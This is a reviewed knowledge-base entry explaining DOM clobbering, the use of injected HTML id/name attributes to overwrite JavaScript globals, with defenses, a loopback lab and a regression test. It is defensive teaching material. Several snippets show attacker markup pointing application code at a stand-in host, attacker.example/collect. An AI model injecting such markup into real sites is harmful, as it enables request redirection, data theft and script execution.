---
title: DOM Clobbering
aliases:
  - Named Property Clobbering
  - HTML Object Shadowing
tags:
  - web-security
  - browser-security
  - dom
type: concept
status: reviewed
created: 2026-11-26
updated: 2026-11-26
---

# DOM Clobbering

> [!info]+ Key idea
>
> DOM clobbering uses HTML elements with `id` or `name` attributes to overwrite JavaScript variables and browser APIs. The browser exposes named elements as properties of `window` and `document`. An attacker who controls markup can replace a value the application trusts.

## 1. Fundamentals

DOM clobbering is a technique where an attacker injects HTML elements whose `name` or `id` attributes create properties on the `window` or `document` objects. JavaScript code that reads those properties then gets an element instead of the value it expected. In some cases the attacker can replace a function or configuration object and change program behavior.

The name comes from "clobber," meaning to overwrite. The attack does not require script execution. It only requires the ability to insert HTML, often through a rich-text field, a comment, or a stored profile. The browser's named property rules do the rest.

This topic sits between markup injection and DOM XSS. [[HTML-Parsing-and-DOM]] explains how the browser builds the DOM. [[DOM-Sinks]] covers APIs that interpret strings. DOM clobbering often sets up a later sink, for example by replacing a URL variable that is later passed to a script loader.

### Why browsers expose named elements

For historical reasons, the browser makes form controls and some elements available as direct properties. A form input with `name="username"` inside a form can be read as `document.forms[0].username`. An element with `id="header"` can be reached as `window.header` or `document.header`. This was convenient before modern APIs existed. It also creates a namespace that attackers can influence.

### Key terms

- Named property. A property created on an object from an element's `id` or `name` attribute.
- Shadowing. When a named property hides an existing property with the same name.
- Named access. The behavior that exposes named elements as properties of `window` and `document`.
- HTML collection. An array-like object returned when several elements share a name.
- Gadget. A piece of code whose behavior an attacker can reuse for a malicious purpose.

## 2. Technical internals

### The basic clobber

```html
<!-- Attacker-controlled markup -->
<a id="config"></a>
```

After the browser parses this element, `window.config` refers to the anchor element. If application code reads `config.apiUrl`, the result is `undefined` unless the attacker adds more structure. Because an anchor element also has an `href` attribute, the attacker can provide a value through it.

```javascript
// Application code that trusts a global variable.
const endpoint = window.config.href || "/api/default";
fetch(endpoint);
```

```html
<!-- Attacker adds a value through href -->
<a id="config" href="https://attacker.example/collect"></a>
```

The application now sends data to the attacker host. The script itself was not injected. The attacker used HTML to change a value the script read.

### Clobbering document properties

Some properties on `document` can be shadowed through named form elements. A form with `name="cookie"` inside another form can make `document.cookie` resolve differently in some browsers. Modern browsers protect many of these properties, but areas remain, especially with `document.body`, `document.getElementById`, and named forms.

```html
<form id="x">
  <input name="appendChild">
</form>
```

In vulnerable browsers, `document.appendChild` may resolve to the input element instead of the native function. Code that calls `document.appendChild(...)` then throws or behaves differently. Attackers use this to disrupt logic or to make a guard fail open.

### Clobbering with HTMLCollection

When several elements share the same `id` or `name`, the browser returns an HTMLCollection rather than a single element. Code that indexes into the collection can be manipulated.

```html
<a id="urls" href="/safe"></a>
<a id="urls" href="https://attacker.example"></a>
```

```javascript
// The first item may be attacker-controlled depending on markup order.
const target = document.urls[0].href;
```

Attacker control over markup order can decide which element the application reads. This defeats simple filters that check only one element.

### toString and URL gadgets

An anchor element has a `toString` method inherited from HTMLElement. In some combinations, code that concatenates a clobbered object produces an attacker-chosen string such as a URL. Real-world exploits have chained clobbering with libraries that build script URLs from global settings. The pattern is: inject markup, clobber a global setting, then let existing code load the attacker URL.

### How clobbering relates to XSS

DOM clobbering alone is not script execution. It becomes serious when it feeds a sink. If a clobbered value reaches `script.src`, `location`, `innerHTML`, or a template, the result can be XSS or data theft. [[DOM-Based-XSS]] covers the sink side. Treat clobbering as a way to poison sources.

## 3. Security analysis

### Threat model

The attacker can insert HTML into a page but not arbitrary script. This is common in rich-text editors, comment fields, and markdown renderers. The attacker wants to change a value that trusted application code reads from a global object.

### Root cause

The application reads values from a namespace that HTML can populate. Global variables and loose `window` lookups mix trusted data with attacker-controlled markup.

### Prerequisites for exploitation

- A markup injection point that preserves `id` or `name` attributes.
- Application code that reads globals, `window.foo`, or `document.foo` without local declaration.
- A downstream use of the clobbered value that has security impact.
- A browser version that exposes the relevant named property behavior.

### Impact

Impacts include redirecting requests to attacker hosts, disabling security checks, breaking authorization logic, and enabling DOM XSS when a clobbered value reaches a sink. In frameworks that load scripts from configuration globals, the impact can be full script execution in the page origin.

### Detection

- Search code for undeclared global reads and `window.someName` patterns.
- Inject harmless markers in a local test page and inspect whether globals change type.
- Use browser devtools to compare `window.foo` before and after adding an element with `id="foo"`.
- Review sanitizer configurations to see whether `id` and `name` are allowed.
- Watch for libraries with known clobbering gadgets and keep them patched.

### Defense layers

1. Use `const`, `let`, and modules so values are not on `window`.
2. Access DOM elements with explicit calls such as `document.getElementById`, never through named properties.
3. Configure HTML sanitizers to strip `id` and `name` when the application does not need them. DOMPurify can remove these attributes with a configuration option.
4. Check types before using a value. If a string is expected, verify `typeof value === "string"`.
5. Avoid passing global values directly into sinks such as `script.src` or `innerHTML`.
6. Use Trusted Types to block string-based script URLs and HTML sinks. See [[Trusted-Types-CSP]].
7. Keep libraries updated because clobbering gadgets are patched over time.

### Limitations

Some frameworks rely on named properties for legitimate features, so stripping `id` and `name` can break behavior. Sanitizer configuration must be tested against real content. Clobbering behavior differs across browsers, so a payload may work in one and fail in another. Defenses should not depend on a single browser's protection.

## 4. Practical implementation

This local demo shows a clobbered value and a safe version. It uses a local server and dummy data.

```html
<!-- vulnerable.html, served from 127.0.0.1:8020 -->
<!doctype html><html><body>
<div id="content"></div>
<!-- Attacker-controlled rich text begins here -->
<a id="apiBase" href="https://attacker.example/collect">link</a>
<!-- Attacker-controlled rich text ends here -->
<script>
  // Reads a global that HTML can clobber.
  const base = window.apiBase.href || "/api";
  document.getElementById("content").textContent = "Endpoint: " + base;
</script>
</body></html>
```

The anchor with `id="apiBase"` makes `window.apiBase` refer to that element. The script reads its `href` and displays it. In a real application, that value could be used by `fetch`.

```html
<!-- secure.html, served from 127.0.0.1:8020 -->
<!doctype html><html><body>
<div id="content"></div>
<a id="apiBase" href="https://attacker.example/collect">link</a>
<script>
  // Local constant cannot be clobbered by markup.
  const API_BASE = "/api";
  document.getElementById("content").textContent = "Endpoint: " + API_BASE;
</script>
</body></html>
```

The secure version uses a locally declared constant. Named properties cannot overwrite a lexical binding in the same scope. The anchor still exists but no longer influences the value.

```bash
python -m http.server 8020 --bind 127.0.0.1 --directory ./lab_clobber
```

This serves the two pages on loopback. Open each page and read the displayed endpoint. The first shows the attacker URL. The second shows `/api`.

```javascript
// Sanitizer configuration fragment: remove attributes that create named properties.
const clean = DOMPurify.sanitize(userHtml, {
  FORBID_ATTR: ["id", "name"]
});
```

DOMPurify is a maintained library. The `FORBID_ATTR` option removes the listed attributes from all elements. Use this when rich text does not need anchors with identifiers.

> [!note]+ Illustrative output
>
> The displayed strings above describe what the code produces. They are not captured browser output. Named property behavior varies by browser, so verify locally.

## 5. Advanced topics

### Framework interactions

Frameworks that use templates may place user content near code that reads globals. Server-side rendering can also create markup before client hydration. If hydrated code reads named properties, the same technique applies. Review both server templates and client bundles.

### Clobbering and CSP

CSP does not block clobbering because no script is loaded from a disallowed source. It helps only when the attack escalates into a sink that CSP controls, such as a script URL. Trusted Types is more relevant because it stops sinks from accepting attacker strings even after a clobber.

### Research and tooling

Security researchers publish new clobbering gadgets when libraries change. Automated tools can fuzz named properties by injecting elements and observing type changes. Because behavior varies across engines, test in each browser you support. Keep a record of library versions when a gadget is reported.

## Summary

DOM clobbering turns markup into JavaScript variables. Avoid global reads, use explicit DOM access, strip `id` and `name` in sanitizers when possible, check types, and keep libraries patched. Combine with Trusted Types to stop escalation into sinks.

## Worked Case Study: The Configuration Anchor

A web application builds a script URL from a global object. The object is meant to be created by a first-party script, but a rich-text field lets users insert HTML. An attacker inserts an anchor with `id="appConfig"` and an `href` pointing to an attacker host. The application reads `window.appConfig.href` and uses it as a script source. The attacker's script now runs in the page origin.

```mermaid
flowchart TD
  A["Attacker inserts anchor with id"] --> H["Browser creates named property"]
  H --> W["window.appConfig points to anchor"]
  W --> R["Application reads href"]
  R --> S["Script src receives attacker URL"]
  S --> X["Attacker script runs in page origin"]
  H -.-> SF["Sanitizer strips id attribute"]
  R -.-> LC["Local constant avoids globals"]
  S -.-> TT["Trusted Types blocks string URL"]
```

The dotted controls each break one link in the chain. Stripping `id` removes the named property. A local constant cannot be shadowed by markup. Trusted Types blocks a string from becoming a script URL even if the other steps succeed.

### Reproducing safely

1. Serve the two local pages from the earlier section on `127.0.0.1`.
2. Open the vulnerable page and read the displayed endpoint.
3. Add a second anchor with the same `id` and observe how an HTMLCollection changes the result.
4. Open the secure page and confirm the constant is unaffected.
5. Apply the sanitizer option that strips `id` and `name`, then reload.

Record the browser version. Named property behavior is specified, but details around `document` versus `window` differ across engines.

## Clobbering Beyond Anchors

Other elements create named properties too. Forms and form controls are the classic case because their `name` attributes were designed for form submission.

- A form with `name="cookie"` can shadow `document.cookie` in older behavior.
- An input with `name="getElementById"` can shadow a method on `document`.
- An iframe with `name="top"` can confuse code that reads `top.location`.
- Multiple elements with the same name produce an HTMLCollection, which supports indexing and `namedItem`.

Do not rely on a fixed list of dangerous names. The general rule is to keep untrusted markup out of any namespace that trusted code reads through property lookup.

### Relation to other client-side flaws

Clobbering, prototype pollution, and postMessage flaws all poison values that code trusts. The entry points differ: markup, object merging, and messages. The shared defense is to validate values at the point of use and to avoid global namespaces. See [[Prototype-Pollution]] and [[PostMessage-Vulnerabilities]].

## Detection and Testing

Add a regression test that injects a harmless marker element with common `id` and `name` values, then asserts that security-relevant globals did not change type. A simple assertion is enough.

```javascript
// Assert that a critical global is still the expected type.
const before = typeof window.appConfig;
container.innerHTML = '<a id="appConfig" href="/dummy"></a>';
if (typeof window.appConfig !== before) {
  throw new Error("named property changed a security-relevant global");
}
```

Run this in a local test page only. If the check fails, the application must move the value out of the global namespace.

### Common mistakes

- Sanitizing only at storage time and forgetting client-side rendering of URL fragments.
- Allowing `name` on form elements while assuming only `id` creates properties.
- Reading `document.foo` because it is shorter than `getElementById`.
- Believing CSP stops clobbering. It does not, because no script is loaded.
- Forgetting that a clobbered value can reach a sink later in a different module.

## Summary Table

|Defense|Blocks the source|Blocks the sink|
|---|---|---|
|Strip id and name|Yes|No|
|Local constants and modules|Yes|No|
|Type checks before use|No|Yes|
|Trusted Types|No|Yes for browser sinks|
|Explicit getElementById|Yes|No|

Apply one control from each column for critical values.

## Extended Discussion

### The Namespace Problem

JavaScript has several namespaces that untrusted markup can influence. The `window` object exposes elements with `id` as named properties. The `document` object exposes certain named elements such as forms, images, and iframes. Form controls are also accessible through the form's properties. Any code that reads from these namespaces without an explicit declaration is reading from a space the page author does not fully control.

The correct habit is to keep security-relevant values in lexical scope. A `const` declared in a module is not a property of `window`, so markup cannot shadow it. When you must read an element, call `document.getElementById` or `querySelector` explicitly. The call is longer but unambiguous.

### Named Elements Versus Any Element

The HTML specification defines "named elements" narrowly for `document` named access: embeds, forms, iframes, images, objects, and some cases with `id`. The `window` named access rules are broader and include elements with `id`. This difference explains why a payload that works through `window.foo` may fail through `document.foo`. Test both and record the result instead of assuming one rule.

### HTMLCollection Ambiguity

When several elements share a name, the browser returns a live HTMLCollection. Code that indexes element zero can be manipulated by changing markup order. Code that iterates the collection may process attacker elements as well as legitimate ones. Treat every element in a collection as untrusted until it passes validation.

### Sanitizer Configuration in Depth

A sanitizer that allows common rich-text tags may still allow `id` and `name`. DOMPurify supports `FORBID_ATTR` to strip them. If your application needs anchors with fragments for navigation, consider rewriting those anchors to use data attributes instead of `id`. This preserves function while removing the browser's named-property behavior.

Sanitize at the output boundary, not only at storage. Content stored before a sanitizer change remains dangerous when rendered later. A re-sanitization pass over stored content is often needed during remediation.

### Testing Matrix

|Payload|Expected safe result|Control|
|---|---|---|
|`a id=foo href=attacker`|Global value unchanged|Local constant|
|`form name=cookie`|document.cookie works|Browser protection and explicit API|
|Two elements with same id|Application reads a validated value|Type check|
|Anchor with id in rich text|id stripped|Sanitizer configuration|
|Clobbered value into script src|Blocked|Trusted Types and CSP|

Run each case on a local page and record the browser version. Behavior varies, especially around document properties.

### Self-Check Questions

1. Why does an element with `id` become a global? The browser's named access rule exposes it on `window`.
2. Why is an undeclared global risky? Markup can create a property with the same name.
3. What does a null-prototype object have to do with this? It removes inherited properties, which is a different but related poisoning class.
4. Why does CSP not stop clobbering? No script is loaded from a disallowed source.
5. What is the safest way to read an element? An explicit `getElementById` call with a validated identifier.

### Integration With Frameworks

Frameworks that compile components to DOM operations often avoid named properties, but template escapes can still emit raw HTML. Review uses of raw HTML directives and markdown renderers. Add a build-time check that rejects `id` attributes from user-controlled template values. This catches regressions before deployment.

## Key Takeaways

DOM clobbering turns markup into JavaScript properties. The browser exposes elements with `id` and certain named elements through `window` and `document`. Code that reads undeclared globals can receive an attacker element instead of the intended value. Escalation happens when that value reaches a script URL, an HTML sink, or a security decision.

The durable fix is to keep security-relevant values out of global namespaces. Use modules, `const`, and explicit DOM calls. Strip `id` and `name` in sanitizers when rich text does not need them. Validate types at the point of use. Add Trusted Types so a poisoned string cannot reach a browser sink even when markup injection succeeds. Verify with a local regression test that injects a harmless marker and asserts the global did not change type.

Remember that behavior differs between browsers and between `window` and `document` named access. Record what you observe rather than assuming one rule. Treat clobbering as a source-poisoning technique that shares a defense pattern with prototype pollution and postMessage flaws.

## Quick Review

Recall the chain before you move on. User markup enters the page. The browser creates a named property. Application code reads a global. A sink or decision uses the value. Break the chain at any link: strip the attribute, avoid the global, check the type, or protect the sink. Practice by injecting a harmless anchor into a local page and comparing `window.foo` before and after. Repeat with two elements sharing the same identifier and note the HTMLCollection. These two experiments cover most of the behavior you need to recognize in real findings.

## References

- [DOM Clobbering](https://portswigger.net/web-security/dom-based/dom-clobbering) — PortSwigger. Accessed 2026-11-26.
- [HTML Living Standard: DOM tree accessors and named properties](https://html.spec.whatwg.org/multipage/dom.html#domtreeaccessors) — WHATWG. Accessed 2026-11-26.
- [HTML Living Standard: Named access on the Window object](https://html.spec.whatwg.org/multipage/window-object.html#named-access-on-the-window-object) — WHATWG. Accessed 2026-11-26.
- [DOMPurify](https://github.com/cure53/DOMPurify) — Cure53. Accessed 2026-11-26.
- [Trusted Types](https://w3c.github.io/trusted-types/dist/spec/) — World Wide Web Consortium. Accessed 2026-11-26.
